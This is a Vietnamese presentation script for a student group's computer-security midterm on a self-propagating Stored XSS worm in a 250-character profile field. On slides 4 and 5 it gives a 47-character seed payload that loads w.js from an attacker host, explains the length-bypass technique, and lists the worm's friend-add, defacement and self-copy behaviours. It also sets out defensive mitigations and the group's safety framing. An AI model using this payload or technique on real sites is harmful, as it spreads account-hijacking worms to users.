# Kịch bản Thuyết trình Slide Chi tiết (Bảo vệ Giữa kỳ — 10 phút)

> **Học phần:** An toàn máy tính  
> **Đề tài:** Nghiên cứu & mô phỏng cơ chế Self-Propagation XSS Worm qua trường *Brief Description* (giới hạn 250 ký tự)  
> **Tệp slide tương ứng:** `deliverables/computer_security_midterm.pptx` (10 slide)  
> **Nhóm thực hiện (Nhóm 3):**
> 1. **Nguyễn Đức Quang** — 23001918 (Nhóm trưởng)
> 2. **Nguyễn Văn Tài** — 23001927
> 3. **Hà Minh Quang** — 23001916  
>
> ⚖️ **Nguyên tắc cốt lõi:**
> - **Cân bằng thời lượng tuyệt đối:** Chia đều 10 phút cho 3 thành viên (~3 phút 20 giây / người, dung sai ±10 giây).
> - **Liêm chính học thuật & Trung thực khoa học:** Tuyên bố rõ ràng phần demo là **mô hình mô phỏng an toàn cục bộ (Node.js)** trên dữ liệu giả lập, **không** ngụy tạo bằng chứng tấn công hệ thống thật (9 ca kiểm thử trên lab thật được công bố minh bạch ở trạng thái `BLOCKED`).
> - **Khai báo AI (Mức 2 — đồng sáng tạo):** Nêu rõ phạm vi AI hỗ trợ và trách nhiệm học thuật của nhóm.

---

## I. Ma trận Phân công & Cân đối Thời lượng (Presentation Matrix)

| Thành viên | Slide phụ trách | Nội dung chuyên môn chính | Thời lượng dự kiến | Tỷ trọng |
|---|---|---|:---:|:---:|
| **Nguyễn Đức Quang**<br>*(23001918 - Nhóm trưởng)* | **Slide 1, 6, 7**<br>*(+ Khai báo AI & Bế mạc ở Slide 10)* | • Khai mạc, mục tiêu, thành viên & phạm vi an toàn<br>• Môi trường thử nghiệm & mô hình mô phỏng an toàn<br>• Quy trình kiểm thử tự động 12/12 PASS & minh chứng<br>• Khai báo sử dụng AI Mức 2 & Lời cảm ơn | **~3 phút 25 giây**<br>(~205 giây) | **34.2%** |
| **Nguyễn Văn Tài**<br>*(23001927)* | **Slide 2, 4, 5** | • Khái niệm Stored XSS & Luồng dữ liệu 4 bước<br>• Thách thức 250 ký tự & Kỹ thuật rút gọn Payload Bypass<br>• Kiến trúc 3 thành phần & Phân biệt 3 tầng giới hạn | **~3 phút 25 giây**<br>(~205 giây) | **34.2%** |
| **Hà Minh Quang**<br>*(23001916)* | **Slide 3, 8, 9**<br>*(+ Tổng kết & Phân công ở Slide 10)* | • Nguyên lý XSS Worm, chu trình lây lan & 3 hành vi tấn công<br>• Tính trung thực khoa học, 9 ca BLOCKED & giả định<br>• Biện pháp phòng chống đa tầng & Bản chất HttpOnly<br>• Tổng kết bài học & Bảng phân công nhiệm vụ | **~3 phút 10 giây**<br>(~190 giây) | **31.6%** |
| **TOÀN ĐỘI** | **10 Slides** | **Toàn bộ nội dung báo cáo giữa kỳ** | **~10 phút 00 giây** | **100%** |

---

## II. Quy tắc Trình diễn & Phối hợp Nhóm (Stage Etiquette)

1. **Vị trí đứng:**
   - Cả 3 thành viên đứng cùng phía màn chiếu, không đứng che khuất slide.
   - Người đang nói đứng ở vị trí trung tâm / gần bục phát biểu; hai bạn còn lại đứng thẳng, hướng mắt về phía khán giả và người thuyết trình, hỗ trợ bấm slide hoặc chỉ laser khi cần.
2. **Kỹ thuật chuyển giao (Handoff Cue):**
   - Không chuyển lượt đột ngột hoặc ngập ngừng. Mỗi người kết thúc phần của mình bằng một câu kết nối tự nhiên, giới thiệu rõ tên bạn tiếp theo và nội dung bạn đó sắp trình bày.
3. **Thao tác trực quan:**
   - Dùng bút laser hoặc con trỏ chuột trỏ chính xác vào các vùng dữ liệu quan trọng: con số `47/250`, dòng trạng thái `12/12 PASS`, bảng `BLOCKED`, hoặc sơ đồ kiến trúc.

---

## III. Kịch bản Thuyết trình Chi tiết Từng Slide (Verbatim Script)

---

### PHẦN 1: MỞ ĐẦU & TỔNG QUAN HỌC THUẬT
*(Người trình bày: **Nguyễn Đức Quang** — Thời lượng: **0:50**)*

#### Slide 1 — Giới thiệu đề tài, Mục tiêu & Phạm vi an toàn
- **Thời lượng:** 0:00 – 0:50 (50 giây)
- **Visual trên màn hình:** Slide 1 hiển thị tiêu đề lớn `Self-Propagation XSS Worm`, tên 3 thành viên, MSV và hộp phạm vi an toàn màu đỏ/vàng nổi bật.
- **Mục tiêu slide:** Tạo ấn tượng chuyên nghiệp, nêu rõ đề tài, giới thiệu nhóm và khẳng định ngay cam kết an toàn, trung thực khoa học.

> **[LỜI THOẠI — NGUYỄN ĐỨC QUANG]:**
>
> *"Kính thưa thầy giáo và các bạn sinh viên,*
>
> *Em tên là **Nguyễn Đức Quang**, nhóm trưởng Nhóm 3. Đồng hành cùng em trong buổi báo cáo giữa kỳ hôm nay là hai bạn: **Nguyễn Văn Tài** và **Hà Minh Quang**.*
>
> *Đề tài nhóm em nghiên cứu và báo cáo là: **Nghiên cứu cơ chế Self-Propagation XSS Worm và kỹ thuật vượt qua giới hạn độ dài payload trên trường Brief Description**.*
>
> *Trước khi đi sâu vào nội dung kỹ thuật, đại diện nhóm em xin được khẳng định rõ **nguyên tắc an toàn và đạo đức nghề nghiệp**: Toàn bộ kết quả thực nghiệm trong bài tập này được nhóm xây dựng và kiểm chứng hoàn toàn trên **mô hình mô phỏng cục bộ an toàn**. Nhóm tuyệt đối không thực hiện tấn công, không phát tán mã độc hay sửa đổi dữ liệu trên bất kỳ hệ thống và tài khoản người dùng thật nào.*
>
> *Để giúp thầy và các bạn nắm được bản chất lỗ hổng nền tảng Stored XSS, em xin trân trọng kính mời bạn **Nguyễn Văn Tài** bắt đầu phần trình bày kỹ thuật."*

---

### PHẦN 2: CƠ SỞ KỸ THUẬT & BÀI TOÁN GIỚI HẠN PAYLOAD
*(Người trình bày: **Nguyễn Văn Tài** — Thời lượng: **3:25**)*

#### Slide 2 — Khái niệm & Bản chất của Stored XSS
- **Thời lượng:** 0:50 – 1:55 (65 giây)
- **Visual trên màn hình:** Slide 2 hiển thị phân loại `OWASP A03: Injection · CWE-79`, sơ đồ luồng dữ liệu 4 bước: (1) Nhập liệu → (2) Lưu trữ → (3) Hiển thị → (4) Thực thi, kèm hộp cảnh báo màu vàng về điều kiện thiếu output encoding.
- **Mục tiêu slide:** Giải thích mạch lạc cơ chế Stored XSS, làm rõ điểm yếu chí tử nằm ở bước hiển thị dữ liệu ra HTML mà không encode.

> **[LỜI THOẠI — NGUYỄN VĂN TÀI]:**
>
> *"Xin cảm ơn bạn Đức Quang. Kính thưa thầy và các bạn,*
>
> *Để hiểu được sâu sắc cơ chế của worm, trước hết chúng ta cần nhìn lại lỗ hổng nền tảng: **Stored XSS** — được xếp vào danh mục **OWASP Top 10 A03 Injection** và định danh **CWE-79**.*
>
> *Khác với Reflected XSS chỉ ảnh hưởng tức thời qua URL, Stored XSS xảy ra qua một luồng dữ liệu 4 bước khép kín:*
>
> 1. *Bước một — **Nhập liệu**: Kẻ tấn công chèn đoạn mã JavaScript độc hại vào một trường dữ liệu người dùng, ở đây là trường Brief Description.*
> 2. *Bước hai — **Lưu trữ**: Máy chủ ứng dụng nhận dữ liệu và lưu nguyên văn chuỗi payload độc hại này vào Cơ sở dữ liệu.*
> 3. *Bước ba — **Hiển thị**: Khi bất kỳ người dùng nào ghé thăm trang hồ sơ, máy chủ lấy dữ liệu từ DB và render trực tiếp ra HTML mà **hoàn toàn không được mã hóa (output encoding)**.*
> 4. *Bước bốn — **Thực thi**: Trình duyệt nạn nhân hiểu nhầm đoạn text đó là mã script hợp lệ và thực thi nó ngay trong phiên đăng nhập của nạn nhân.*
>
> *Hậu quả là: mã độc được lưu vĩnh viễn trên máy chủ, biến trang hồ sơ thành một 'bẫy ngầm' tấn công mọi người dùng truy cập. Vậy làm thế nào từ một lỗi chèn mã đơn lẻ này, kẻ tấn công có thể nhân bản nó thành một worm tự lây lan? Em xin mời bạn **Hà Minh Quang** phân tích tiếp ở slide sau."*

---

#### Slide 3 — Nguyên lý XSS Worm & Chu trình Tự lan truyền (Self-Propagation)
*(Người trình bày: **Hà Minh Quang** — Thời lượng: **1:10**)*

- **Thời lượng:** 1:55 – 3:05 (70 giây)
- **Visual trên màn hình:** Slide 3 so sánh bảng giữa *XSS thường* vs *XSS Worm*, biểu đồ kết hợp `CWE-79 + CWE-352`, và 3 hộp hành vi: (a) Tự kết bạn, (b) Đổi About me, (c) Ghi lại payload vào Brief Description.
- **Mục tiêu slide:** Phân biệt rạch ròi XSS thường và XSS Worm; chứng minh bản chất worm là sự cộng hưởng giữa XSS và CSRF; nêu rõ 3 hành vi bắt buộc của đề bài.

> **[LỜI THOẠI — HÀ MINH QUANG]:**
>
> *"Xin cảm ơn bạn Tài. Kính thưa thầy và các bạn,*
>
> *Nếu như một cuộc tấn công XSS thông thường chỉ gây hại cục bộ một lần — ví dụ như đánh cắp cookie hay hiển thị popup — thì **XSS Worm** tạo ra một bước nhảy vọt về sức tàn phá nhờ cơ chế **tự nhân bản (Self-Propagation)**.*
>
> *Lịch sử an toàn thông tin đã ghi nhận bài học kinh điển từ worm **Samy** trên mạng xã hội MySpace năm 2005, lây nhiễm hơn một triệu người dùng chỉ trong 20 giờ. Về mặt bản chất kiến trúc, một XSS Worm là sự cộng hưởng giữa hai lỗ hổng:*
> - ***CWE-79 (XSS)***: *Đưa mã JavaScript vào thực thi hợp lệ trong ngữ cảnh trình duyệt của nạn nhân.*
> - ***CWE-352 (CSRF)***: *Lợi dụng chính phiên đăng nhập đó để âm thầm phát các HTTP request mang quyền hạn của nạn nhân mà người dùng không hề hay biết.*
>
> *Cụ thể trong đề tài của nhóm em, worm được thiết kế để tự động thực thi **3 hành vi đồng thời**:*
> - *Hành vi thứ nhất: Tự động gửi request để nạn nhân **kết bạn với tài khoản kẻ tấn công**.*
> - *Hành vi thứ hai: Chỉnh sửa trường About me của nạn nhân thành thông điệp khẳng định chủ quyền: **'Tài khoản này đã bị Hack bởi 23001918'** — đây chính là mã sinh viên của bạn Đức Quang.*
> - *Và hành vi thứ ba — mấu chốt của tính tự lan truyền: **Tự động sao chép chính đoạn payload ban đầu vào trường Brief Description của nạn nhân**.*
>
> *Nhờ hành vi thứ ba này, bất kỳ người thứ ba nào ghé thăm hồ sơ của nạn nhân lại tiếp tục bị lây nhiễm, tạo nên chu trình lan truyền theo cấp số nhân.*
>
> *Tuy nhiên, đề bài đặt ra một thách thức rất lớn: trường Brief Description bị giới hạn độ dài cực kỳ ngặt nghèo. Bạn **Nguyễn Văn Tài** sẽ phân tích giải pháp kỹ thuật giải quyết bài toán này."*

---

#### Slide 4 — Thách thức Giới hạn 250 ký tự & Kỹ thuật Rút gọn Payload
*(Người trình bày: **Nguyễn Văn Tài** — Thời lượng: **1:15**)*

- **Thời lượng:** 3:05 – 4:20 (75 giây)
- **Visual trên màn hình:** Slide 4 nổi bật chỉ số `47 / 250 ký tự (PASS)`, đoạn payload `<script src=http://10.0.2.5:8000/w.js></script>`, và 3 gạch đầu dòng kỹ thuật rút gọn.
- **Mục tiêu slide:** Chỉ ra mâu thuẫn giữa kích thước worm và giới hạn trường; phân tích giải pháp Link-based worm; chứng minh payload 47 ký tự đáp ứng hoàn hảo yêu cầu đề bài.

> **[LỜI THOẠI — NGUYỄN VĂN TÀI]:**
>
> *"Kính thưa thầy, đây chính là bài toán kỹ thuật cốt lõi mà đề tài yêu cầu giải quyết.*
>
> *Trong bài giảng lý thuyết thông thường, một Self-contained XSS Worm — tức là con sâu chứa toàn bộ logic bên trong thẻ script — đòi hỏi dung lượng tối thiểu từ 1.000 đến 1.500 ký tự. Trong khi đó, trường Brief Description của ứng dụng bị chặn cứng ở mức **tối đa 250 ký tự**.*
>
> *Nếu cố tình nhét toàn bộ mã nguồn vào, chuỗi sẽ bị cắt cụt (truncate) ngay tại ký tự thứ 250, làm hỏng cú pháp JavaScript và cuộc tấn công thất bại hoàn toàn.*
>
> *Để vượt qua rào cản này, nhóm em áp dụng chiến thuật **Link-based XSS Worm**: Thay vì lưu toàn bộ thân con sâu trên hồ sơ, chúng ta biến trường Brief Description thành một **con trỏ siêu gọn**, chỉ làm duy nhất một nhiệm vụ là tham chiếu tới file JavaScript đặt trên máy chủ bên ngoài do kẻ tấn công kiểm soát.*
>
> *Đoạn payload cụ thể của nhóm em có dạng:*  
> `<script src=http://10.0.2.5:8000/w.js></script>`
>
> *Để tối ưu hóa từng byte dữ liệu (Payload Length Restriction Bypass), nhóm đã áp dụng 3 kỹ thuật:*
> 1. *Lược bỏ hoàn toàn dấu nháy kép quanh URL — trình duyệt HTML parser vẫn hiểu cú pháp hợp lệ.*
> 2. *Tối giản tên file thành duy nhất một ký tự: `w.js`.*
> 3. *Sử dụng địa chỉ IP trực tiếp kèm cổng rút gọn.*
>
> *Kết quả kiểm thử thực nghiệm bằng script `payload/check_length.py` cho thấy: Payload chỉ chiếm đúng **47 ký tự** trên tổng số 250 ký tự cho phép, tức là chưa tới 19% giới hạn! Toàn bộ logic tấn công phức tạp được giải phóng và chuyển sang file `w.js`.*
>
> *Vậy kiến trúc mạng và luồng giao tiếp giữa các thành phần diễn ra như thế nào? Chúng ta cùng quan sát Slide số 5."*

---

#### Slide 5 — Kiến trúc Hệ thống & Phân biệt Ba tầng Giới hạn Kỹ thuật
*(Người trình bày: **Nguyễn Văn Tài** — Thời lượng: **1:05**)*

- **Thời lượng:** 4:20 – 5:25 (65 giây)
- **Visual trên màn hình:** Slide 5 hiển thị mô hình tương tác 3 bên: Trình duyệt Nạn nhân ↔ Ứng dụng Web Mục tiêu ↔ Web Server Tấn công (`w.js`), cùng bảng phân tích 3 tầng giới hạn kỹ thuật bên dưới.
- **Mục tiêu slide:** Minh họa trực quan luồng mạng 3 bước; làm rõ sự khác biệt giữa giới hạn lưu trữ dữ liệu và giới hạn thực thi mã nhằm tránh nhầm lẫn học thuật.

> **[LỜI THOẠI — NGUYỄN VĂN TÀI]:**
>
> *"Trên màn hình là kiến trúc tổng thể gồm 3 thực thể tham gia:*
> - *Thứ nhất: **Trình duyệt của nạn nhân**.*
> - *Thứ hai: **Ứng dụng web mục tiêu** (nơi tồn tại lỗ hổng Stored XSS).*
> - *Thứ ba: **Web server tấn công** — được dựng bằng `exploit.py` hoặc Python HTTP module — chuyên làm nhiệm vụ lưu trữ và phân phối file `w.js`.*
>
> *Quá trình tấn công diễn ra theo 3 nhịp:*
> - *Nhịp 1: Kẻ tấn công cấy hạt mầm (Seed payload 47 ký tự) vào hồ sơ của mình.*
> - *Nhịp 2: Nạn nhân truy cập xem hồ sơ, trình duyệt render thẻ script và tự động phát một HTTP GET request tới Web server tấn công để kéo file `w.js` về.*
> - *Nhịp 3: File `w.js` được nạp và thực thi trực tiếp trong ngữ cảnh phiên của nạn nhân, tự động bắn các HTTP POST request về ứng dụng web để sửa hồ sơ và tiếp tục phát tán.*
>
> *Ở đây, nhóm em muốn đặc biệt làm rõ **3 tầng giới hạn kỹ thuật** để tránh nhầm lẫn rất phổ biến:*
> 1. *Giới hạn thứ nhất là **Giới hạn trường lưu trữ (250 ký tự)**: Chỉ áp dụng cho chuỗi string lưu trong cơ sở dữ liệu.*
> 2. *Giới hạn thứ hai là **Kích thước file tải về**: File `w.js` nằm trên server ngoài nên **hoàn toàn không bị giới hạn độ dài**, có thể chứa hàng nghìn dòng code tùy ý.*
> 3. *Giới hạn thứ ba là **Điều kiện thực thi**: Việc đoạn mã có chạy được hay không hoàn toàn **không phụ thuộc vào độ dài 250 ký tự**, mà phụ thuộc vào chính sách bảo mật trình duyệt, CSP, Same-Origin Policy và cơ chế mã hóa dữ liệu của ứng dụng.*
>
> *Để chứng minh các giả thuyết kỹ thuật này một cách tuyệt đối an toàn, nhóm em đã xây dựng mô hình kiểm thử như thế nào? Xin mời nhóm trưởng **Nguyễn Đức Quang** tiếp tục trình bày."*

---

### PHẦN 3: MÔ PHỎNG AN TOÀN, KIỂM THỬ THỰC NGHIỆM & MINH CHỨNG
*(Người trình bày: **Nguyễn Đức Quang** — Thời lượng: **2:10**)*

#### Slide 6 — Môi trường Thử nghiệm & Mô hình Giả lập An toàn
- **Thời lượng:** 5:25 – 6:30 (65 giây)
- **Visual trên màn hình:** Slide 6 hiển thị bảng đối chiếu rõ ràng giữa 2 cột: `✓ Được phép (Mô phỏng an toàn)` và `✕ Không làm (Tuân thủ đạo đức)`.
- **Mục tiêu slide:** Thể hiện sự chững chạc và trách nhiệm học thuật; giải thích rõ vì sao chọn giải pháp mô phỏng Node.js trong bộ nhớ thay vì tấn công liều lĩnh khi chưa có lab an toàn.

> **[LỜI THOẠI — NGUYỄN ĐỨC QUANG]:**
>
> *"Xin cảm ơn bạn Tài. Kính thưa thầy giáo và các bạn,*
>
> *Trong quá trình thực hiện bài tập, một tình huống thực tế đặt ra là: nhóm chưa có một môi trường ứng dụng lab được triển khai và cấu hình xác nhận chính thức từ nhà trường. Đứng trước ranh giới an toàn thông tin, nhóm em kiên quyết **không thử nghiệm trên các hệ thống web thực tế ngoài internet**.*
>
> *Thay vào đó, nhóm đã thiết kế một **mô hình mô phỏng logic chuyên dụng** viết bằng Node.js đặt tại `webroot/w.js`. Mô hình này khởi tạo một không gian dữ liệu giả lập hoàn toàn trong bộ nhớ RAM với các tài khoản kinh điển: Samy (kẻ tấn công), Alice và Boby (các nạn nhân).*
>
> *Trên slide là bảng cam kết phạm vi thực hiện của nhóm:*
> - *Phía bên trái — **Những nội dung nhóm đã thực hiện**:*
>   - *Mô phỏng chính xác thuật toán cập nhật trạng thái hồ sơ của người dùng.*
>   - *Kiểm soát nghiêm ngặt độ dài payload dưới 250 ký tự.*
>   - *Dựng HTTP server độc lập bằng Python trên localhost để kiểm tra việc phân phối mã.*
>   - *Ghi nhận log chi tiết và phân tích giải pháp phòng ngự.*
> - *Phía bên phải — **Những hành vi nhóm kiên quyết loại trừ**:*
>   - *Tuyệt đối không gửi request thật qua mạng; không tự ý kết bạn hay làm sai lệch dữ liệu người dùng thật; không đánh cắp cookie hay token xác thực; và tuyệt đối không báo cáo khống rằng mình đã khai thác thành công một hệ thống thật.*
>
> *Toàn bộ mã nguồn `w.js` chỉ thực hiện in log minh họa từng bước xử lý, đảm bảo an toàn 100% cho môi trường thử nghiệm.*
>
> *Tiếp theo, em xin báo cáo kết quả kiểm thử toàn diện của hệ thống qua Slide 7."*

---

#### Slide 7 — Quy trình Kiểm thử Tự động & Kết quả Thực nghiệm
- **Thời lượng:** 6:30 – 7:35 (65 giây)
- **Visual trên màn hình:** Slide 7 hiển thị nổi bật con số `12/12 PASS`, lệnh chạy duy nhất `python tests/run_all.py`, hệ thống 4 trạng thái, và thư mục minh chứng log thật `deliverables/evidence/`.
- **Mục tiêu slide:** Chứng minh tính chặt chẽ của mã nguồn bằng kiểm thử tự động; làm nổi bật tính năng bảo mật của server `exploit.py` (chặn Path Traversal, kiểm soát Content-Type).

> **[LỜI THOẠI — NGUYỄN ĐỨC QUANG]:**
>
> *"Kính thưa thầy, để đảm bảo tính ổn định và khách quan, nhóm em đã xây dựng một bộ kiểm thử tự động toàn diện được đóng gói trong một lệnh duy nhất: `python tests/run_all.py`.*
>
> *Như thầy và các bạn thấy trên màn hình, toàn bộ **12 trên 12 ca kiểm thử cục bộ đều đạt trạng thái PASS tuyệt đối**. Bộ kiểm thử này rà soát đồng thời 4 khía cạnh:*
> 1. *Thứ nhất: **Kiểm tra cú pháp và độ dài**: Đảm bảo payload luôn nằm trong ngưỡng an toàn 47 ký tự.*
> 2. *Thứ hai: **Kiểm tra logic mô phỏng**: Chạy file `w.js` bằng Node.js, xác nhận luồng xử lý thực hiện đúng và đủ 3 hành vi (kết bạn, sửa About me, nhân bản Brief Description).*
> 3. *Thứ ba: **Kiểm tra máy chủ HTTP `exploit.py`**: Xác nhận server trả về HTTP 200, đúng Content-Type `application/javascript`, và dữ liệu nhận về qua mạng khớp chính xác 100% từng byte với file trên ổ đĩa.*
> 4. *Và đặc biệt, thứ tư: **Kiểm tra tính an toàn của chính máy chủ tấn công**: File `exploit.py` do nhóm viết đã được cài đặt cơ chế phòng vệ chống tấn công **Path Traversal**. Khi thử gửi các request chứa dấu chấm chéo `..` để dò đọc file nhạy cảm trong hệ điều hành, server đều chặn đứng và trả về mã lỗi 404.*
>
> *Toàn bộ bằng chứng log thực thi thật đã được nhóm lưu trữ minh bạch tại thư mục `deliverables/evidence/` từ file 00 đến 03 để phục vụ thẩm định.*
>
> *Tuy nhiên, khoa học đòi hỏi sự trung thực tuyệt đối về những gì chưa làm được. Em xin mời bạn **Hà Minh Quang** trình bày về các rủi ro, hạn chế và giải pháp phòng thủ."*

---

### PHẦN 4: TRUNG THỰC HỌC THUẬT, PHÒNG THỦ & KẾT LUẬN
*(Người trình bày: **Hà Minh Quang** — Thời lượng: **3:10**)*

#### Slide 8 — Tính Trung thực Khoa học: Phân tích 9 ca BLOCKED & Rủi ro
- **Thời lượng:** 7:35 – 8:40 (65 giây)
- **Visual trên màn hình:** Slide 8 hiển thị 2 khối số liệu: `7 ca PASS (cục bộ)` và `9 ca BLOCKED (chờ lab thật)`, cùng danh sách các ca từ T2–T9, T13 và các giả định chưa xác minh.
- **Mục tiêu slide:** Thể hiện tinh thần trung thực khoa học chuẩn mực; công khai thẳng thắn các giới hạn thực tế do thiếu môi trường ứng dụng; chỉ rõ các tham số hiện tại chỉ là placeholder.

> **[LỜI THOẠI — HÀ MINH QUANG]:**
>
> *"Xin cảm ơn bạn Đức Quang. Kính thưa thầy giáo và các bạn,*
>
> *Một trong những yêu cầu quan trọng nhất của học phần là thái độ trung thực khoa học. Nhóm em xin công khai báo cáo: Trong bảng tổng hợp 16 ca kiểm thử của đồ án, nhóm có **7 ca PASS** ở phạm vi mô phỏng cục bộ, và có đúng **9 ca kiểm thử đang ở trạng thái BLOCKED** (từ T2 đến T9 và T13).*
>
> *Lý do 9 ca này bị BLOCKED là vì chúng đòi hỏi phải có một ứng dụng web thật đang chạy với đầy đủ cơ sở dữ liệu và cơ chế phiên thì mới có thể kiểm chứng:*
> - *Liệu form hồ sơ thật có nhận và lưu thẻ script hay không?*
> - *Trình duyệt khi tải trang thật có bị bộ lọc XSS Filter của trình duyệt chặn lại không?*
> - *Và HTTP request sửa hồ sơ có vượt qua được cơ chế kiểm tra CSRF token hay không?*
>
> *Vì chưa có ứng dụng lab được phê duyệt, nhóm xem các thông số như địa chỉ IP `10.0.2.5`, cổng `8000` hay endpoint `/action/profile/edit` là các **tham số giả định (placeholder)**.*
>
> *Nhóm em xin khẳng định lại một lần nữa trước hội đồng: Nhóm **không tuyên bố đã tấn công thành công một hệ thống thật**, và mọi suy đoán đều được tách bạch rõ ràng với kết quả thực nghiệm.*
>
> *Từ góc độ của một kỹ sư an toàn thông tin, mục tiêu cao nhất của việc hiểu cách tấn công là để phòng thủ. Chúng ta cùng chuyển sang Slide 9 để xem xét các biện pháp phòng chống triệt để."*

---

#### Slide 9 — Biện pháp Phòng chống Đa tầng (Mitigation) & Bản chất HttpOnly
- **Thời lượng:** 8:40 – 9:45 (65 giây)
- **Visual trên màn hình:** Slide 9 hiển thị mô hình phòng thủ 4 lớp gắn với mã CWE: 1. Output Encoding (CWE-79), 2. Sanitization (CWE-79), 3. Content Security Policy (CWE-79), 4. Anti-CSRF + SameSite (CWE-352); phía dưới là hộp phân tích đặc biệt: *Vì sao HttpOnly KHÔNG đủ?*
- **Mục tiêu slide:** Trình bày giải pháp phòng ngự có chiều sâu theo nguyên lý Defense-in-Depth; phân tích lỗi tư duy kinh điển về HttpOnly trong bài toán XSS Worm.

> **[LỜI THOẠI — HÀ MINH QUANG]:**
>
> *"Để triệt tiêu hoàn toàn nguy cơ từ Self-Propagation XSS Worm, một hệ thống an toàn cần triển khai chiến lược **phòng thủ đa tầng (Defense-in-Depth)** kết hợp chống cả CWE-79 lẫn CWE-352 qua 4 lớp lá chắn:*
>
> 1. *Lớp 1 — **Output Encoding (Khắc phục gốc rễ CWE-79)**: Khi hiển thị dữ liệu ra màn hình, mọi ký tự nguy hiểm như `<, >, ", '` phải được chuyển đổi thành HTML entities tương ứng (`&lt;, &gt;`). Lúc này, `<script>` chỉ xuất hiện dưới dạng văn bản thuần túy, trình duyệt tuyệt đối không biên dịch thành mã.*
> 2. *Lớp 2 — **Input Sanitization**: Nếu ứng dụng bắt buộc cho phép người dùng định dạng HTML, cần dùng thư viện whitelist chuẩn công nghiệp như HTMLPurifier hoặc DOMPurify để bóc tách triệt để các thẻ `<script>`, `<iframe>` hoặc thuộc tính sự kiện `onerror`.*
> 3. *Lớp 3 — **Content Security Policy (CSP)**: Thiết lập header `Content-Security-Policy: script-src 'self'`. Chính sách này sẽ ngăn chặn ngay lập tức hành vi của Link-based worm, vì trình duyệt sẽ từ chối kết nối và không tải file `w.js` từ domain lạ ngoài hệ thống.*
> 4. *Lớp 4 — **Anti-CSRF & Cookie SameSite (Chặn đứng CWE-352)**: Áp dụng token ngẫu nhiên không thể đoán trước cho mỗi request thay đổi hồ sơ, kết hợp kiểm tra chặt chẽ header `Origin`, `Referer` và đặt cờ `SameSite=Lax` hoặc `Strict` cho session cookie.*
>
> *Đặc biệt, nhóm em xin lưu ý một **bẫy tư duy rất phổ biến**: Nhiều người cho rằng chỉ cần bật cờ **`HttpOnly`** cho cookie là đã an toàn trước XSS Worm. Điều này **hoàn toàn sai lầm**!*
>
> *Bởi vì con worm này không hề có nhu cầu đọc cookie qua `document.cookie`. Nó thực thi trực tiếp từ bên trong trình duyệt của nạn nhân (same-origin), và khi nó phát lệnh HTTP POST sửa hồ sơ, chính trình duyệt sẽ **tự động đính kèm cookie phiên hợp lệ** vào request. Do đó, chỉ có kết hợp mã hóa đầu ra và bảo vệ CSRF mới là liều vắc-xin triệt để nhất.*
>
> *Và để khép lại bài thuyết trình hôm nay, chúng ta cùng nhìn lại toàn bộ quá trình thực hiện tại Slide 10."*

---

#### Slide 10 — Tổng kết, Phân công Công việc & Khai báo Sử dụng AI
*(Người trình bày: **Hà Minh Quang** [0:20] $\rightarrow$ **Nguyễn Đức Quang** [0:25] — Thời lượng: **0:45**)*

- **Thời lượng:** 9:45 – 10:30 (45 giây)
- **Visual trên màn hình:** Slide 10 hiển thị 3 khối nội dung: Kết luận đề tài, Bảng phân công 3 thành viên, và Khung Khai báo AI Mức 2 (Đồng sáng tạo).
- **Mục tiêu slide:** Tổng kết ngắn gọn; minh bạch đóng góp đồng đều của 3 người; thực hiện khai báo AI đúng chuẩn mực theo quy định của môn học; gửi lời cảm ơn trang trọng.

> **[LỜI THOẠI — HÀ MINH QUANG (Tổng kết & Phân công)]:**
>
> *"Kính thưa thầy, tóm lại qua đề tài này, nhóm em đã làm rõ được nguyên lý tự lan truyền của XSS Worm, giải quyết thành công bài toán thắt nút cổ chai 250 ký tự bằng kỹ thuật link-based an toàn, và xây dựng mô hình kiểm thử tự động 12/12 PASS.*
>
> *Về mặt đóng góp nội dung, nhóm em đã phân bổ công việc hết sức đồng đều:*
> - *Bạn **Nguyễn Đức Quang** phụ trách tổng hợp kiến trúc, lập trình mô hình mô phỏng, kịch bản test và điều phối.*
> - *Bạn **Nguyễn Văn Tài** phụ trách nghiên cứu cơ chế Stored XSS, tối ưu hóa payload bypass và cấu hình web server.*
> - *Bản thân em — **Hà Minh Quang** — phụ trách phân tích chu trình sâu máy tính, xây dựng hệ thống sơ đồ, báo cáo rủi ro khoa học và các giải pháp phòng ngự.*
>
> *Sau đây, em xin nhường lời lại cho bạn nhóm trưởng Đức Quang để báo cáo về tính liêm chính trong việc sử dụng AI và bế mạc bài thuyết trình."*

---

> **[LỜI THOẠI — NGUYỄN ĐỨC QUANG (Khai báo AI & Bế mạc)]:**
>
> *(Đức Quang bước lên bục trung tâm, giọng tự tin, trang trọng)*
>
> *"Kính thưa thầy và các bạn,*
>
> *Tuân thủ quy định của giảng viên trong đề bài, nhóm em xin **công khai minh bạch mức độ áp dụng Trí tuệ nhân tạo (AI)**:*
>
> *Nhóm sử dụng AI ở **MỨC 2 — ĐỒNG SÁNG TẠO**:*
> - *Mọi ý tưởng cốt lõi, xác định phạm vi an toàn đạo đức, thiết kế giải pháp bypass, phân chia nhiệm vụ và thiết lập kịch bản kiểm thử đều do **ba sinh viên trong nhóm trực tiếp tư duy và quyết định**.*
> - *AI đóng vai trò như một trợ lý đồng sáng tạo: hỗ trợ nhóm chuẩn hóa khung tài liệu kỹ thuật, gợi ý cú pháp test tự động và tra cứu chuẩn mực CWE/OWASP.*
> - *Toàn bộ mã nguồn và tài liệu đều được sinh viên biên tập, trực tiếp chạy kiểm chứng trên máy tính cá nhân và **chịu trách nhiệm học thuật cao nhất** về tính chính xác.*
>
> *Nhóm 3 xin chân thành cảm ơn thầy giáo và toàn thể các bạn đã chú ý lắng nghe. Nhóm em rất mong nhận được những câu hỏi nhận xét và góp ý từ thầy để đề tài được hoàn thiện hơn nữa! Em xin trân trọng cảm ơn!"*

---

## IV. Sổ tay Phản biện & Q&A Dự phòng (Defense Cheat Sheet)

Dưới đây là các câu hỏi hóc búa giảng viên thường đặt ra cho từng thành viên, kèm câu trả lời chuẩn xác giúp nhóm ghi điểm tuyệt đối trong phần hỏi đáp:

### 1. Dành cho bạn Nguyễn Văn Tài (Chuyên môn: Lỗ hổng & Payload)
- **Câu hỏi 1:** *"Tại sao em không dùng thẻ `<img>` với thuộc tính `onerror` như đề bài gợi ý mà lại dùng `<script src=...>`?"*
